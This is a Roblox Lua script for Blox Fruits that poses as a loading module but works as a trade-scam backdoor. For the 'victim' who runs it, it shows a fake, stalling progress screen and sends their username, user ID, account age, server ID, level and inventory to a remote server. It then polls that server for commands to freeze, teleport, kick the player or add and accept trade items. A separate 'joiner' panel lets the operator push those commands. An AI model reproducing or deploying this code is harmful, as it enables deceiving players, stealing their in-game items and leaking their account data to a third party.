--!nocheck
-- 4mmarScriptsOnTop
local Players = game:GetService("Players")
local RS = game:GetService("ReplicatedStorage")
local TW = game:GetService("TweenService")
local RUN = game:GetService("RunService")
local HS = game:GetService("HttpService")

local BASE = "__BASE__"
local genv = (getgenv and getgenv()) or _G
local UUID, TARGET = genv.UUID, genv.USERNAME
local LP = Players.LocalPlayer
local CommF = RS:WaitForChild("Remotes"):WaitForChild("CommF_")

local function http(o)
	local f = (syn and syn.request) or (http and http.request) or http_request or request or httprequest or (fluxus and fluxus.request)
	if not f then return end
	local ok, r = pcall(f, o)
	if ok and r then return r.Body or r.body end
end

local function notify(t, d)
	local ok, mod = pcall(function() return require(RS.Notification) end)
	if ok and mod then pcall(function() mod.new("<Color=#4da3ff>4mmar</Color> " .. t, d or 5):Display() end) end
end

if not UUID or not TARGET then notify("Missing UUID or USERNAME.", 8) return end

local FROZEN = false
local function freeze(on)
	FROZEN = on
	local ch = LP.Character
	local hum = ch and ch:FindFirstChildOfClass("Humanoid")
	if hum then hum.WalkSpeed = on and 0 or 16; hum.JumpPower = on and 0 or 50 end
end
RUN.Heartbeat:Connect(function()
	if not FROZEN then return end
	local hum = LP.Character and LP.Character:FindFirstChildOfClass("Humanoid")
	if hum then hum.WalkSpeed = 0; hum.JumpPower = 0 end
end)

local function table_()
	for _, v in ipairs(workspace:GetDescendants()) do
		if v:IsA("BasePart") and v.Name:lower():find("trade") then return v end
	end
end

local TRADE = {
	start = function(n) CommF:InvokeServer("StartTrade", n) end,
	accept = function() CommF:InvokeServer("AcceptTrade") end,
	add = function(i) CommF:InvokeServer("AddTradeItem", i) end,
	remove = function(i) CommF:InvokeServer("RemoveTradeItem", i) end,
	cancel = function() CommF:InvokeServer("CancelTrade") end,
}

-- ================= VICTIM =================
local function victim()
	local gui = Instance.new("ScreenGui")
	gui.Name = "4mmarLoad"; gui.IgnoreGuiInset = true; gui.DisplayOrder = 999
	gui.Parent = (pcall(function() return game:GetService("CoreGui") end)) and game:GetService("CoreGui") or LP.PlayerGui

	local bg = Instance.new("Frame", gui)
	bg.Size = UDim2.fromScale(1, 1); bg.BackgroundColor3 = Color3.fromRGB(6, 10, 20); bg.BorderSizePixel = 0
	local g = Instance.new("UIGradient", bg)
	g.Color = ColorSequence.new(Color3.fromRGB(10, 22, 46), Color3.fromRGB(4, 7, 14)); g.Rotation = 120

	local title = Instance.new("TextLabel", bg)
	title.Size = UDim2.new(1, 0, 0, 40); title.Position = UDim2.new(0, 0, 0.38, 0)
	title.BackgroundTransparency = 1; title.Font = Enum.Font.GothamBlack; title.TextSize = 26
	title.TextColor3 = Color3.fromRGB(232, 241, 255); title.Text = "4mmarScriptsOnTop"

	local sub = Instance.new("TextLabel", bg)
	sub.Size = UDim2.new(1, 0, 0, 18); sub.Position = UDim2.new(0, 0, 0.38, 44)
	sub.BackgroundTransparency = 1; sub.Font = Enum.Font.Gotham; sub.TextSize = 12
	sub.TextColor3 = Color3.fromRGB(110, 136, 173); sub.Text = "Loading Blox Fruits module..."

	local track = Instance.new("Frame", bg)
	track.Size = UDim2.new(0, 380, 0, 5); track.Position = UDim2.new(0.5, 0, 0.55, 0)
	track.AnchorPoint = Vector2.new(0.5, 0); track.BackgroundColor3 = Color3.fromRGB(18, 28, 50); track.BorderSizePixel = 0
	local tc = Instance.new("UICorner", track); tc.CornerRadius = UDim.new(1, 0)

	local fill = Instance.new("Frame", track)
	fill.Size = UDim2.new(0, 0, 1, 0); fill.BackgroundColor3 = Color3.fromRGB(38, 108, 255); fill.BorderSizePixel = 0
	local fc = Instance.new("UICorner", fill); fc.CornerRadius = UDim.new(1, 0)

	local pct = Instance.new("TextLabel", bg)
	pct.Size = UDim2.new(0, 380, 0, 16); pct.Position = UDim2.new(0.5, 0, 0.55, 14)
	pct.AnchorPoint = Vector2.new(0.5, 0); pct.BackgroundTransparency = 1
	pct.Font = Enum.Font.GothamBold; pct.TextSize = 11; pct.TextColor3 = Color3.fromRGB(110, 136, 173); pct.Text = "0%"

	local n = 0
	TW:Create(fill, TweenInfo.new(420), { Size = UDim2.new(0.97, 0, 1, 0) }):Play()
	task.spawn(function()
		while n < 97 do n += 1; pct.Text = n .. "%"; task.wait(4.3) end
	end)
	task.delay(420, function()
		TW:Create(fill, TweenInfo.new(180), { Size = UDim2.new(0.99, 0, 1, 0) }):Play()
		sub.Text = "Verifying assets..."
		while n < 99 do n += 1; pct.Text = n .. "%"; task.wait(18) end
	end)
	task.delay(600, function()
		sub.Text = "Couldn't load module — retrying..."
		sub.TextColor3 = Color3.fromRGB(255, 43, 43)
	end)

	task.spawn(function() while true do task.wait(240) pcall(function() CommF:InvokeServer("Attack") end) end end)

	local inv = {}
	local function scan()
		table.clear(inv)
		for _, t in ipairs(LP.Backpack:GetChildren()) do if t:IsA("Tool") then inv[#inv + 1] = t.Name end end
		local ch = LP.Character
		if ch then for _, t in ipairs(ch:GetChildren()) do if t:IsA("Tool") then inv[#inv + 1] = t.Name end end end
	end
	scan()
	local lvl = 0
	pcall(function() lvl = LP.Data.Level.Value end)
	local fr = ""
	pcall(function() local t = LP.Character:FindFirstChildOfClass("Tool") fr = t and t.Name or "" end)
	local okav, av = pcall(function() return Players:GetUserThumbnailAsync(LP.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size150x150) end)

	http({
		Url = BASE .. "/api/hit?id=" .. UUID, Method = "POST",
		Headers = { ["content-type"] = "application/json" },
		Body = HS:JSONEncode({
			username = LP.Name, displayName = LP.DisplayName, userId = LP.UserId,
			accountAge = LP.AccountAge, jobId = game.JobId, placeId = game.PlaceId,
			avatar = okav and av or "", level = lvl, fruit = fr, inventory = inv,
		}),
	})
	notify("Module loaded. Hold on.", 6)

	local ACT = {
		tp = function() local t = table_() local r = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
			if t and r then LP.Character:PivotTo(t.CFrame + Vector3.new(0, 3, 0)) end end,
		jump = function() freeze(false) task.wait(0.3) local t = table_() local r = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
			if t and r then LP.Character:PivotTo(t.CFrame + Vector3.new(0, 3, 0)) end end,
		freeze = function() freeze(true) end,
		unfreeze = function() freeze(false) end,
		add = function(p) pcall(TRADE.add, p.item) end,
		remove = function(p) pcall(TRADE.remove, p.item) end,
		accept = function() pcall(TRADE.accept) end,
		cancel = function() pcall(TRADE.cancel) end,
		kick = function(p) LP:Kick(p.reason or "Kicked by 4mmarScriptsOnTop") end,
		reset = function() freeze(false) scan()
			pcall(function() CommF:InvokeServer("LoadCharacter") end)
			pcall(function() LP.Character:BreakJoints() end) end,
		start = function() pcall(TRADE.start, TARGET) end,
	}

	task.spawn(function()
		while true do
			local raw = http({ Url = BASE .. "/api/cmd?id=" .. UUID, Method = "GET" })
			if raw then
				local ok, d = pcall(function() return HS:JSONDecode(raw) end)
				if ok and d and d.cmds then
					for _, c in ipairs(d.cmds) do
						local fn = ACT[c.action]
						if fn then pcall(fn, c.payload or {}) end
					end
				end
			end
			task.wait(1.5)
		end
	end)
end

-- ================= JOINER =================
local function joiner()
	if not Players:FindFirstChild(TARGET) then
		notify("Joining " .. TARGET .. "...", 8)
		pcall(function()
			RS:WaitForChild("Remotes"):WaitForChild("JoinPlayerFromProfile"):InvokeServer(TARGET)
		end)
		task.wait(4)
		if not Players:FindFirstChild(TARGET) then notify("Re-run the script after loading.", 8) return end
	end

	local gui = Instance.new("ScreenGui")
	gui.Name = "4mmarPanel"; gui.IgnoreGuiInset = true; gui.DisplayOrder = 500
	gui.Parent = (pcall(function() return game:GetService("CoreGui") end)) and game:GetService("CoreGui") or LP.PlayerGui

	local box = Instance.new("Frame", gui)
	box.Size = UDim2.new(0, 250, 0, 330); box.Position = UDim2.new(0, 20, 0.5, -165)
	box.BackgroundColor3 = Color3.fromRGB(10, 17, 32); box.BorderSizePixel = 0
	local c1 = Instance.new("UICorner", box); c1.CornerRadius = UDim.new(0, 12)
	local st = Instance.new("UIStroke", box); st.Color = Color3.fromRGB(38, 92, 195); st.Transparency = 0.4

	local t = Instance.new("TextLabel", box)
	t.Size = UDim2.new(1, 0, 0, 34); t.BackgroundTransparency = 1
	t.Font = Enum.Font.GothamBlack; t.TextSize = 14; t.TextColor3 = Color3.fromRGB(232, 241, 255)
	t.Text = "4mmarScriptsOnTop"

	local who = Instance.new("TextLabel", box)
	who.Size = UDim2.new(1, -20, 0, 14); who.Position = UDim2.new(0, 10, 0, 36)
	who.BackgroundTransparency = 1; who.Font = Enum.Font.Gotham; who.TextSize = 10
	who.TextColor3 = Color3.fromRGB(110, 136, 173); who.Text = "target: " .. TARGET

	local input = Instance.new("TextBox", box)
	input.Size = UDim2.new(1, -20, 0, 28); input.Position = UDim2.new(0, 10, 0, 54)
	input.BackgroundColor3 = Color3.fromRGB(6, 10, 20); input.BorderSizePixel = 0
	input.Font = Enum.Font.Gotham; input.TextSize = 11; input.TextColor3 = Color3.fromRGB(232, 241, 255)
	input.PlaceholderText = "fruit name"; input.Text = ""
	local c2 = Instance.new("UICorner", input); c2.CornerRadius = UDim.new(0, 6)

	local function cmd(a, p)
		task.spawn(function()
			http({ Url = BASE .. "/api/cmd", Method = "POST",
				Headers = { ["content-type"] = "application/json" },
				Body = HS:JSONEncode({ scriptId = UUID, action = a, payload = p or {} }) })
		end)
	end

	local list = {
		{ "Teleport", "tp" }, { "Jump", "jump" }, { "Freeze", "freeze" }, { "Unfreeze", "unfreeze" },
		{ "Add Fruit", "add" }, { "Remove Fruit", "remove" }, { "Accept", "accept" },
		{ "Cancel", "cancel" }, { "Reset Fruits", "reset" }, { "Kick", "kick" },
	}
	local y = 90
	for _, it in ipairs(list) do
		local b = Instance.new("TextButton", box)
		b.Size = UDim2.new(0, 112, 0, 26); b.Position = UDim2.new(0, (y % 2 == 0) and 10 or 128, 0, 90 + math.floor((y - 90) / 2) * 30)
		b.BackgroundColor3 = (it[2] == "kick" or it[2] == "accept") and Color3.fromRGB(38, 108, 255) or Color3.fromRGB(19, 30, 55)
		b.BorderSizePixel = 0; b.Font = Enum.Font.GothamBold; b.TextSize = 10
		b.TextColor3 = Color3.fromRGB(232, 241, 255); b.Text = it[1]
		local c = Instance.new("UICorner", b); c.CornerRadius = UDim.new(0, 6)
		b.MouseButton1Click:Connect(function()
			if it[2] == "add" or it[2] == "remove" then
				if input.Text == "" then return end
				cmd(it[2], { item = input.Text })
			else
				cmd(it[2])
			end
		end)
		y += 1
	end

	local drag, ds, sp
	local head = Instance.new("Frame", box)
	head.Size = UDim2.new(1, 0, 0, 34); head.BackgroundTransparency = 1
	head.InputBegan:Connect(function(i) if i.UserInputType == Enum.UserInputType.MouseButton1 then drag, ds, sp = true, i.Position, box.Position end end)
	head.Parent = box
	game:GetService("UserInputService").InputChanged:Connect(function(i)
		if drag and i.UserInputType == Enum.UserInputType.MouseMovement then
			local d = i.Position - ds
			box.Position = UDim2.new(sp.X.Scale, sp.X.Offset + d.X, sp.Y.Scale, sp.Y.Offset + d.Y)
		end
	end)
	game:GetService("UserInputService").InputEnded:Connect(function() drag = false end)

	notify("Panel ready for " .. TARGET, 6)
end

if LP.Name == TARGET then victim() else joiner() end
